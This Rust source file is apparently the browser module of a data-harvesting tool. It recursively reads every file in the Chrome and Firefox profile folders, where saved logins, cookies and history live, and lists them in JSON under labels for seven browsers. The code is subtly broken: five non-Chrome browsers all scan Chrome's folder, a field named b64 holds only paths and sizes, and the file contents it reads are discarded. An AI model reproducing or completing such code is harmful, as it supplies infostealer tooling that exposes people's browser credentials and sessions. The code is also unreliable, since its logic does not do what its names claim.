// src/modules/browsers.rs
use serde_json::{json, Value};
use std::fs;

fn read_file(path: &str) -> Option<Vec<u8>> {
    fs::read(path).ok()
}

fn scan_dir(root: &str) -> Vec<(String, Vec<u8>)> {
    let mut out = vec![];
    fn walk(dir: &std::path::Path, out: &mut Vec<(String, Vec<u8>)>) {
        if let Ok(rd) = fs::read_dir(dir) {
            for e in rd.flatten() {
                let p = e.path();
                if p.is_dir() { walk(&p, out); }
                else if let Ok(data) = fs::read(&p) {
                    out.push((p.to_string_lossy().to_string(), data));
                }
            }
        }
    }
    walk(std::path::Path::new(root), &mut out);
    out
}

fn collect_chrome(name: &str) -> Value {
    let base = dirs::data_local_dir().map(|p| p.join("Google").join("Chrome").join("User Data"));
    match base {
        Some(p) if p.is_dir() => {
            let files = scan_dir(&p.to_string_lossy());
            let b64: Vec<_> = files.iter().take(200).map(|(p, d)| json!({"path": p, "size": d.len()})).collect();
            json!({"browser": name, "files": b64})
        }
        _ => json!({"browser": name, "files": []}),
    }
}

pub fn chrome() -> Value { collect_chrome("chrome") }
pub fn edge() -> Value { collect_chrome("edge") }
pub fn brave() -> Value { collect_chrome("brave") }
pub fn opera() -> Value { collect_chrome("opera") }
pub fn yandex() -> Value { collect_chrome("yandex") }
pub fn vivaldi() -> Value { collect_chrome("vivaldi") }
pub fn firefox() -> Value {
    let base = dirs::data_dir().map(|p| p.join("Mozilla").join("Firefox").join("Profiles"));
    match base {
        Some(p) if p.is_dir() => {
            let files = scan_dir(&p.to_string_lossy());
            let b64: Vec<_> = files.iter().take(200).map(|(p, d)| json!({"path": p, "size": d.len()})).collect();
            json!({"browser": "firefox", "files": b64})
        }
        _ => json!({"browser": "firefox", "files": []}),
    }
}
pub fn all() -> Value {
    json!({
        "chrome": chrome(),
        "edge": edge(),
        "brave": brave(),
        "opera": opera(),
        "yandex": yandex(),
        "vivaldi": vivaldi(),
        "firefox": firefox(),
    })
}
